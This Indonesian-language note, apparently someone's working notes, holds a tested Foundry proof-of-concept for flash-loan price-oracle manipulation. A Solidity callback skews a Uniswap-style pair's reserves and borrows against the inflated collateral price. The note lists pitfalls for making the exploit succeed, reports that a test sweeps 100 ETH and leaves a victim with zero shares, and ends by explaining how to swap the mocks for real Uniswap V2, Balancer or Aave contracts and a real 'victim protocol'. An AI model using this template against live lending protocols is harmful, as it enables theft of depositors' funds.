# Template PoC yang SUDAH DIUJI (mock, tanpa RPC)

Jalankan di `/root/ladang-dana/lab-zero` (`foundry.toml` wajib `via_ir = true`, kalau tidak: Stack too deep).
Hasil terverifikasi: `forge test -vv` → **4 passed**, POC1 harga 1 → 99,73×, POC2 korban 0 share, POC3 sapu 100 ETH.

## Jebakan yang sudah ditemukan (jangan ulangi)
1. **`Pair.swap` mock**: invariant `K` harus dibandingkan ke `r0*r1` (reserve sebelum swap). Kalau dibandingkan ke saldo setelah input masuk, fee 0,3% membuat `K` selalu revert.
2. **Flash lender**: cukup `approve(amount+fee)`; JANGAN `transfer` manual ke lender lalu biarkan ia menarik lagi (dobel → revert `allow`).
3. **via_ir wajib** untuk `onFlashLoan` dengan banyak variabel lokal.
4. Setiap mock harus menyertakan **kontrol negatif** (vault dengan share sehat) — kalau kontrol juga "berhasil", POC-nya salah alat, bukan salah target.

Kerangka POC1 (inti):
```solidity
function onFlashLoan(uint256 amount, uint256 fee, bytes calldata) external returns (bytes32) {
    require(msg.sender == address(fl), "auth");
    // 1. geser harga: buang debt ke pair
    (uint112 r0, uint112 r1,) = pair.getReserves();
    uint256 inWithFee = amount * 997;
    uint256 out = uint256(r0) * inWithFee / (uint256(r1) * 1000 + inWithFee);
    debt.transfer(address(pair), amount);
    pair.swap(out, 0, address(this));
    // 2. pinjam terhadap harga palsu
    uint256 bal = collateral.balanceOf(address(this));
    (uint112 n0, uint112 n1,) = pair.getReserves();
    uint256 value = bal * (uint256(n1) * 1e18 / uint256(n0)) / 1e18;
    collateral.approve(address(lender), bal);
    lender.borrow(value * 75 / 100, bal);
    // 3. keluar: jual lagi sebagian collateral agar bisa bayar pinjaman
    //    (approve ke lender saja; jangan transfer manual ke fl)
    return keccak256("ERC3156FlashBorrower.onFlashLoan");
}
```

Ganti mock → kontrak nyata: `Pair` → pair UniV2 asli, `FlashLender` → Balancer V2 Vault (`flashLoan`, fee 0) atau Aave V3 `flashLoanSimple` (0,05%), `Lender` → protokol korban.
